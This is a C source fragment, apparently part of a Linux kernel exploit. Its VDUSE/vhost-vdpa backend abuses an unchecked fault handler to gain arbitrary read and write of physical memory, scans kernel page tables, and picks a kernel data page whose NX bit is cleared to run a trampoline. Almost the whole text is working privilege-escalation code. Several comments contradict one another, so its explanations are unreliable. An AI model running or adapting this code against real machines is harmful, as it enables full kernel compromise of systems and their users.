                                 MAP_SHARED, st->domain_fd, (off_t)iova);
            /* The slot holds the frame the entry names; the position inside
             * that frame is the frame's own offset. */
            uint64_t within = physical & (LMM_VDUSE_PAGE - 1);
            int failed;

            if (mapping == MAP_FAILED) return -errno;
            /* Touch the frame with a load before storing. A load installs a
             * writable page table entry because the mapping allows writes,
             * so the store below then needs no fault of its own. That
             * matters: the kernel's shared-fault path dirties the page and
             * reads its mapping, which for a slab-backed frame still holds
             * a list pointer rather than an address_space, and dereferencing
             * that pointer is what would fault. */
            {
                unsigned char *at = (unsigned char *)mapping + within;

                lmm_bus_armed = 1;
                if (sigsetjmp(lmm_bus_jump, 1) == 0) {
                    volatile unsigned char peek = at[0];

                    (void)peek;
                    lmm_bus_armed = 0;
                } else {
                    lmm_bus_armed = 0;
                    munmap(mapping, LMM_VDUSE_PAGE);
                    return -EIO;
                }
            }
            /* A frame the domain cannot resolve raises SIGBUS on first
             * touch, so the store needs the same guard the read has. */
            lmm_bus_armed = 1;
            failed = sigsetjmp(lmm_bus_jump, 1) != 0;
            if (!failed) {
                unsigned char *dst = (unsigned char *)mapping + within;
                volatile unsigned char peek;

                /* A load through this same mapping separates a failure of
                 * the store from a failure of the mapping itself. */
                if (getenv("LMM_TRACE")) {
                    void *cmp = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                                     MAP_SHARED, st->domain_fd, (off_t)iova);

                    if (cmp == MAP_FAILED)
                        fprintf(stderr, "[trace]   compare mmap failed %d\n", errno);
                    else {
                        lmm_bus_armed = 1;
                        int bad = sigsetjmp(lmm_bus_jump, 1) != 0;

                        if (!bad) {
                            volatile unsigned char v = ((volatile unsigned char *)cmp)[physical & 0xfff];

                            fprintf(stderr, "[trace]   compare load ok (%02x)\n", v);
                        } else {
                            fprintf(stderr, "[trace]   compare load faulted\n");
                        }
                        lmm_bus_armed = 0;
                        munmap(cmp, LMM_VDUSE_PAGE);
                    }
                }
                lmm_bus_armed = 1;
                if (sigsetjmp(lmm_bus_jump, 1) == 0) {
                    dst[0] = ((const unsigned char *)target)[0];
                    peek = dst[0];
                    lmm_bus_armed = 0;
                    if (getenv("LMM_TRACE"))
                        fprintf(stderr, "[trace]   single-byte store ok (%02x)\n", peek);
                    for (size_t i = 1; i < chunk; i++)
                        dst[i] = ((const unsigned char *)target)[i];
                } else {
                    lmm_bus_armed = 0;
                    failed = 1;
                    if (getenv("LMM_TRACE"))
                        fprintf(stderr, "[trace]   even one byte faulted\n");
                }
            }
            lmm_bus_armed = 0;
            munmap(mapping, LMM_VDUSE_PAGE);
            if (failed) {
                if (getenv("LMM_TRACE"))
                    fprintf(stderr, "[trace]   store SIGBUS phys=0x%llx off=%llu\n",
                            (unsigned long long)physical,
                            (unsigned long long)within);
                return -EIO;
            }
        } else {
            int rc = mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1),
                                 target, chunk);
            if (getenv("LMM_TRACE"))
                fprintf(stderr, "[trace]   read iova=0x%llx rc=%d errno=%d\n",
                        (unsigned long long)iova, rc, rc < 0 ? errno : 0);
            if (getenv("LMM_TRACE"))
                fprintf(stderr, "[trace]   frame=0x%llx off=0x%llx "
                                "bytes %02x%02x%02x%02x\n",
                        (unsigned long long)(physical &
                                             ~(uint64_t)(LMM_VDUSE_PAGE - 1)),
                        (unsigned long long)(physical & (LMM_VDUSE_PAGE - 1)),
                        ((const unsigned char *)target)[0],
                        ((const unsigned char *)target)[1],
                        ((const unsigned char *)target)[2],
                        ((const unsigned char *)target)[3]);
            if (rc < 0) return -EIO;
        }
        done += chunk;
    }
    return 0;
}

static int vduse_read(void *state, uint64_t address, void *destination,
                      size_t size)
{
    return transfer(state, address, destination, size, false);
}

static int vduse_write(void *state, uint64_t address, const void *source,
                       size_t size)
{
    return transfer(state, address, (void *)source, size, true);
}

static void vduse_close(void *state)
{
    struct vduse_state *st = state;

    if (!st) return;
    lmm_vduse_release();
    free(st);
}

static const struct lmm_rw_ops vduse_ops = {
    .read = vduse_read,
    .write = vduse_write,
    .close = vduse_close,
};

/* ---- teardown ----------------------------------------------------------- */

void lmm_vduse_release(void)
{
    struct vduse_state *st = g_vduse;

    if (!st) return;
    g_vduse = NULL;

    st->serving = false;
    if (getenv("LMM_STEP")) fprintf(stderr, "[step] release: joining server\n");
    if (st->server_up) pthread_join(st->server, NULL);
    if (getenv("LMM_STEP")) fprintf(stderr, "[step] release: joined\n");

    if (st->window) munmap(st->window, st->window_size);
    if (st->window_fd >= 0) close(st->window_fd);
    if (st->vhost_fd >= 0) close(st->vhost_fd);
    if (st->domain_fd >= 0) close(st->domain_fd);
    if (st->dev_fd >= 0) close(st->dev_fd);

    if (st->vdev_node_made) unlink(st->vdev_node);

    if (st->ctl_fd >= 0) {
        char command[128];

        snprintf(command, sizeof command,
                 "timeout 5 vdpa dev del %s >/dev/null 2>&1", st->name);
        if (system(command) != 0)
            say("could not delete vdpa device %s", st->name);

        if (ioctl(st->ctl_fd, VDUSE_DESTROY_DEV, st->name) < 0)
            say("could not destroy vduse device %s", st->name);
        close(st->ctl_fd);
    }
    ok("released vduse device %s", st->name);
}

/* ---- setup -------------------------------------------------------------- */

static int require(const char *path)
{
    if (access(path, F_OK) == 0) return 0;
    say("%s is missing (drivers not loaded?)", path);
    return -ENOENT;
}

int lmm_rw_open_vduse(struct lmm_rw *rw)
{
    struct vduse_state *st;
    struct vduse_dev_config config;
    struct vduse_vq_config vq;
    struct vduse_iotlb_entry entry;
    uint64_t api_version = 1;
    char path[80];
    int minor = -1;

    fputs("[*] vduse backend: starting\n", stderr);
    if (require("/dev/vduse/control")) return -ENOENT;
    if (require("/sys/bus/vdpa/drivers/virtio_vdpa")) return -ENOENT;
    if (require("/sys/bus/vdpa/drivers/vhost_vdpa")) return -ENOENT;

    st = calloc(1, sizeof *st);
    if (!st) return -ENOMEM;
    st->ctl_fd = -1;
    st->dev_fd = -1;
    st->vhost_fd = -1;
    st->domain_fd = -1;
    st->domain_iova = 0;
    snprintf(st->name, sizeof st->name, "lmm%ld", (long)(getpid() % 9000) + 1000);

    st->ctl_fd = open("/dev/vduse/control", O_RDWR | O_CLOEXEC);
    if (st->ctl_fd < 0) { free(st); return -errno; }
    ioctl(st->ctl_fd, VDUSE_SET_API_VERSION, &api_version);

    memset(&config, 0, sizeof config);
    snprintf(config.name, VDUSE_NAME_MAX, "%s", st->name);
    config.vendor_id = 0x1af4;
    config.device_id = 1; /* VIRTIO_ID_NET: virtqueues but no gendisk */
    config.features = (1ULL << 33) | (1ULL << 32);
    config.vq_num = 2;
    config.vq_align = 4096;
    VDUSE_CFG_NGROUPS = 1;
    VDUSE_CFG_NAS = 1;
    config.config_size = 64;
    if (ioctl(st->ctl_fd, VDUSE_CREATE_DEV, &config)) {
        int saved = errno;

        say("VDUSE_CREATE_DEV failed: %s", strerror(saved));
        close(st->ctl_fd);
        free(st);
        return -saved;
    }
    g_vduse = st;

    snprintf(path, sizeof path, "/dev/vduse/%s", st->name);
    st->dev_fd = open(path, O_RDWR | O_CLOEXEC);
    if (st->dev_fd < 0) { lmm_vduse_release(); return -errno; }

    for (unsigned i = 0; i < config.vq_num; i++) {
        memset(&vq, 0, sizeof vq);
        vq.index = i;
        vq.max_size = 256;
        if (ioctl(st->dev_fd, VDUSE_VQ_SETUP, &vq)) {
            lmm_vduse_release();
            return -errno;
        }
    }
    st->serving = true;
    if (pthread_create(&st->server, NULL, responder, st) == 0)
        st->server_up = true;
    ok("created vduse device %s", st->name);

    char command[160];

    snprintf(command, sizeof command,
             "vdpa dev add mgmtdev vduse name %s >/dev/null 2>&1", st->name);
    if (system(command) != 0) {
        say("vdpa dev add failed (is the vdpa tool installed?)");
        lmm_vduse_release();
        return -ENOENT;
    }

    /* virtio_vdpa drives the map ops that produce an entry backed by the
     * domain file, which is the only way to obtain the domain descriptor. */
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/vhost_vdpa/unbind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "echo virtio_vdpa > /sys/bus/vdpa/devices/%s/driver_override",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/virtio_vdpa/bind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    usleep(300000);

    /* Coherent allocations land high in the ioVA space, so locate the
     * entry instead of assuming it starts at zero. The descriptor comes
     * back as the ioctl's return value. */
    st->domain_fd = -1;
    for (uint64_t start = 0; start <= 0xc0000000ULL; start += 0x1000000ULL) {
        memset(&entry, 0, sizeof entry);
        entry.start = start;
        entry.last = start + 0xffffffULL;
        entry.perm = VDUSE_ACCESS_RW;
        int fd = ioctl(st->dev_fd, VDUSE_IOTLB_GET_FD, &entry);
        if (fd >= 0) {
            st->domain_iova = entry.start;
            st->domain_fd = fd;
            break;
        }
    }
    if (st->domain_fd < 0) {
        say("no domain descriptor (virtio driver did not bind?)");
        lmm_vduse_release();
        return -ENOENT;
    }
    ok("obtained vduse domain descriptor at ioVA 0x%llx", (unsigned long long)st->domain_iova);

    /* vhost_vdpa is what stores a userspace address in map->addr. */
    snprintf(command, sizeof command,
             "timeout 5 sh -c \"printf '%%s' %s > "
             "/sys/bus/vdpa/drivers/virtio_vdpa/unbind\" 2>/dev/null",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "timeout 5 sh -c \"echo vhost_vdpa > "
             "/sys/bus/vdpa/devices/%s/driver_override\" 2>/dev/null",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "timeout 5 sh -c \"printf '%%s' %s > "
             "/sys/bus/vdpa/drivers/vhost_vdpa/bind\" 2>/dev/null",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    usleep(200000);

    /* The vhost-vdpa major is allocated at module load, so find the node
     * by matching the sysfs symlink rather than assuming a number. */
    DIR *directory = opendir("/sys/dev/char");

    if (directory) {
        struct dirent *slot;

        while ((slot = readdir(directory)) != NULL) {
            char link[128], target[512];
            unsigned int slot_major = 0, slot_minor = 0;

            if (sscanf(slot->d_name, "%u:%u", &slot_major, &slot_minor) != 2)
                continue;
            snprintf(link, sizeof link, "/sys/dev/char/%s", slot->d_name);
            ssize_t length = readlink(link, target, sizeof target - 1);

            if (length <= 0) continue;
            target[length] = 0;
            /* Both the vduse character node and the vhost-vdpa one live
             * under the same device directory, so name the driver. */
            if (!strstr(target, "vhost-vdpa")) continue;
            if (strstr(target, st->name)) {
                minor = (int)slot_minor;
                st->vdev_major = (int)slot_major;
                break;
            }
        }
        closedir(directory);
    }
    if (minor < 0) {
        say("no vhost-vdpa device for %s", st->name);
        lmm_vduse_release();
        return -ENOENT;
    }
    snprintf(st->vdev_node, sizeof st->vdev_node, "/dev/vhost-vdpa-%d", minor);
    unlink(st->vdev_node);
    if (mknod(st->vdev_node, S_IFCHR | 0600, makedev(st->vdev_major, minor)) == 0)
        st->vdev_node_made = true;

    st->vhost_fd = open(st->vdev_node, O_RDWR | O_CLOEXEC);
    if (st->vhost_fd < 0) {
        say("could not open %s", st->vdev_node);
        lmm_vduse_release();
        return -errno;
    }
    {
        struct sigaction action;

        memset(&action, 0, sizeof action);
        action.sa_sigaction = lmm_fault_handler;
        action.sa_flags = SA_SIGINFO;
        /* SIGBUS keeps the guard that turns an unmappable frame into a
         * longjmp; only SIGSEGV gets the backtrace. */
        sigaction(SIGSEGV, &action, NULL);
    }
    signal(SIGBUS, lmm_bus_handler);
    signal(SIGTERM, lmm_vduse_terminate);
    signal(SIGINT, lmm_vduse_terminate);
    ioctl(st->vhost_fd, VHOST_SET_OWNER, 0);
    {
        struct {
            uint64_t first;
            uint64_t last;
        } range = {0};

        if (ioctl(st->vhost_fd, VHOST_VDPA_GET_IOVA_RANGE, &range) == 0)
            ok("device accepts ioVA 0x%llx..0x%llx",
               (unsigned long long)range.first,
               (unsigned long long)range.last);
        else if (getenv("LMM_TRACE"))
            fprintf(stderr, "[trace] iova range query failed %d\n", errno);
    }

    /* vhost_vdpa_va_map() resolves uaddr through find_vma(), so the physical
     * addresses we want to name must lie inside a shared file mapping. One
     * window covering all of physical memory is enough. */
    /* The vulnerable fault handler calls pfn_to_page() with no bounds check,
     * so the window must not name an address past the end of physical RAM. */
    int saved_errno = 0;
    bool window_ok = false;
    /* The frame is named by uaddr itself, so the window has to span every
     * physical address we may name. */
    st->window_size = highest_ram_end() + (1ULL << 20);
    st->window_size &= ~((1ULL << 30) - 1);
    if (!st->window_size) st->window_size = 1ULL << 30;
    st->window_fd = memfd_create("lmm-window", 0);
    if (st->window_fd >= 0 && ftruncate(st->window_fd, (off_t)st->window_size) == 0) {
        /* vhost_vdpa_va_map() derives the frame from the *userspace address*
         * of uaddr, and lookups add the physical address to the window base,
         * so the base has to stay low enough that base + physical cannot wrap.
         * Address zero is not always free -- some guests keep /dev/zero there
         * -- so try progressively higher bases until one is free. */
        /* The base has to be zero: the fault derives the frame from
         * uaddr >> PAGE_SHIFT, so any nonzero base shifts every frame we
         * name. Some guests keep a page mapped at address zero, and that
         * page belongs to /dev/zero rather than to anything we own, so it
         * can be displaced. */
        st->window = mmap(NULL, st->window_size, PROT_READ | PROT_WRITE,
                          MAP_SHARED | MAP_NORESERVE | MAP_FIXED_NOREPLACE,
                          st->window_fd, 0);
        if (st->window == MAP_FAILED) {
            saved_errno = errno;
            if (errno == EEXIST) {
                munmap(NULL, LMM_VDUSE_PAGE);
                st->window = mmap(NULL, st->window_size, PROT_READ | PROT_WRITE,
                                  MAP_SHARED | MAP_NORESERVE | MAP_FIXED,
                                  st->window_fd, 0);
                if (st->window != MAP_FAILED) window_ok = true;
            }
        } else {
            window_ok = true;
        }
        if (!window_ok) {
            st->window = NULL;
            errno = saved_errno;
        }
    }
    if (st->window_fd < 0) {
        say("could not create the window file (%s)", strerror(errno));
    } else if (!window_ok) {
        say("could not place the address window (%s)", strerror(errno));
    }
    if (!window_ok) {
        lmm_vduse_release();
        return -ENOMEM;
    }
    ok("bound %s to vhost_vdpa", st->name);
    st->window_va = (uint64_t)(uintptr_t)st->window;
    ok("address window covers 0x%llx..0x%llx",
       (unsigned long long)st->window_va,
       (unsigned long long)(st->window_va + st->window_size));
    /* Prove the window is really resident where we think it is, because
     * find_vma() in the kernel has to resolve addresses inside it. */
    {
        volatile unsigned char *probe =
            (volatile unsigned char *)st->window + (st->window_size >> 1);
        unsigned char value;

        *probe = 0x5a;
        value = *probe;
        ok("window self-test %s", value == 0x5a ? "passed" : "FAILED");
        *probe = 0;
    }

    /* Remember where the kernel image lives so the probe below has a target
     * whose expected contents are known from the on-disk image. */
    {
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            char *colon = strchr(line, ':');

            if (!colon) continue;
            if (strncmp(colon + 1, " System RAM", 11) != 0) continue;
            if (sscanf(line, " %lx-", &st->probe_at) == 1) break;
        }
        if (iomem) fclose(iomem);
    }

    /* Rather than installing one entry for all of physical memory, which pins
     * millions of struct pages and makes every unmap scan them, install a
     * single-page entry on demand. */

    st->pgdir_shift = 39;
    /* Sweep the address we name, to find out whether the failure depends on
     * the value rather than on the sequence. */
    if (getenv("LMM_PROBE_VHOST")) {
        struct {
            __u32 type;
            __u32 asid;
            struct vhost_iotlb_msg msg;
        } m;

        for (int pass = 0; pass < 2; pass++) {
            if (pass == 1) {
                /* Drop every entry the previous pass installed, so the next
                 * round starts from an empty address space. */
                struct {
                    __u32 type;
                    __u32 asid;
                    struct vhost_iotlb_msg msg;
                } inv;

                memset(&inv, 0, sizeof inv);
                inv.type = VHOST_IOTLB_MSG_V2;
                inv.msg.type = VHOST_IOTLB_INVALIDATE;
                inv.msg.iova = 0;
                inv.msg.size = ~0ULL;
                {
                    ssize_t dropped = write(st->vhost_fd, &inv, sizeof inv);

                    say("probe invalidate all -> %zd", dropped);
                }
            }
            for (uint64_t step = 0; step < 3; step++) {
                uint64_t uaddr =
                    (uint64_t)(uintptr_t)st->window + step * (1ULL << 28);

                if (pass == 0) {
                    memset(&m, 0, sizeof m);
                    m.type = VHOST_IOTLB_MSG_V2;
                    m.msg.type = VHOST_IOTLB_BATCH_BEGIN;
                    {
                        ssize_t begun = write(st->vhost_fd, &m, sizeof m);

                        (void)begun;
                    }
                }
                memset(&m, 0, sizeof m);
                m.type = VHOST_IOTLB_MSG_V2;
                m.msg.type = VHOST_IOTLB_UPDATE;
                m.msg.iova = LMM_VDUSE_IOVA + step * LMM_VDUSE_PAGE;
                m.msg.size = LMM_VDUSE_PAGE;
                m.msg.uaddr = uaddr;
                m.msg.perm = VHOST_ACCESS_RW;
                ssize_t written = write(st->vhost_fd, &m, sizeof m);

                say("probe pass=%d iova=0x%llx uaddr=0x%llx -> %zd", pass,
                    (unsigned long long)m.msg.iova,
                    (unsigned long long)uaddr, written);
                if (step == 2 && pass == 0) {
                    memset(&m, 0, sizeof m);
                    m.type = VHOST_IOTLB_MSG_V2;
                    m.msg.type = VHOST_IOTLB_BATCH_END;
                    say("probe pass=%d batch_end -> %zd", pass,
                        write(st->vhost_fd, &m, sizeof m));
                }
            }
        }
    }

    if (translate_boot(st) < 0) {
        say("could not recover the kernel image mapping");
        lmm_vduse_release();
        return -ENOENT;
    }

    st->ready = true;
    /* Borrow one page of the direct map as the scratch region. Which page is
     * arbitrary, so find one the kernel has already marked executable: the
     * trampoline is written there and then run, and a non-executable page
     * faults on the first instruction fetched from it. */
    /* The scratch has to be an ordinary writable, non-executable page: the
     * bridge clears the NX bit of its page table entry for as long as the
     * trampoline runs and puts it back afterwards. Kernel data is exactly
     * that, and unlike an arbitrary page of free memory it is known to be
     * backed and mapped. */
    /* The bridge runs a short trampoline out of this page, so the page has
     * to be writable and non-executable: the bridge clears the NX bit of the
     * page table entry for as long as the trampoline runs and puts it back
     * afterwards. Scan physical memory through the direct map, which covers
     * every byte of RAM, and take the first page that qualifies. Scanning
     * rather than assuming keeps this working wherever the kernel happens to
     * place its sections. */
    {
        static const char *const sections[] = {" Kernel data", " Kernel bss"};
        uint64_t end = highest_ram_end();

        if (!end) return -ENOENT;
        /* Look in the kernel's own writable sections first. They are small,
         * they are mapped for as long as the kernel runs, and they are
         * writable and non-executable by construction, so a page there is
         * found in a handful of walks rather than by scanning all of memory
         * a page at a time. Only if neither yields anything is memory
         * scanned, and that scan is bounded. */
        for (unsigned pass = 0; pass < 2 && !st->scratch; pass++) {
            for (size_t i = 0; i < sizeof sections / sizeof *sections; i++) {
                uint64_t low = 0, high = 0;

                if (kernel_section_span(sections[i], &low, &high)) continue;
                for (uint64_t physical = low; physical + 4096 <= high;
                     physical += 4096) {
                    uint64_t address = st->page_offset + physical;
                    uint64_t entry = 0;

                    if (read_kernel_pte(st, address, &entry)) continue;
                    if ((entry & (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) !=
                        (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) continue;
                    if (!(entry & LMM_PTE_NX)) continue;
                    st->scratch = address;
                    break;
                }
            }
            if (st->scratch) break;
            /* Nothing in the kernel's sections qualifies; fall back to a
             * bounded sweep of memory above the first 16 MiB. */
            for (uint64_t physical = 16ULL << 20;
                 physical + 4096 <= end && physical < ((256ULL) << 20);
                 physical += 4096) {
                uint64_t address = st->page_offset + physical;
                uint64_t entry = 0;

                if (read_kernel_pte(st, address, &entry)) continue;
                if ((entry & (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) !=
                    (LMM_PTE_PRESENT | LMM_PTE_WRITABLE)) continue;
                if (!(entry & LMM_PTE_NX)) continue;
                st->scratch = address;
                break;
            }
        }
        if (getenv("LMM_STEP") && st->scratch)
            fprintf(stderr, "[step] scratch 0x%llx\n",
                    (unsigned long long)st->scratch);
        if (!st->scratch) return -ENOENT;
    }
    return lmm_rw_bind(rw, &vduse_ops, st, st->scratch, 64, LMM_VDUSE_PAGE);
}

#endif
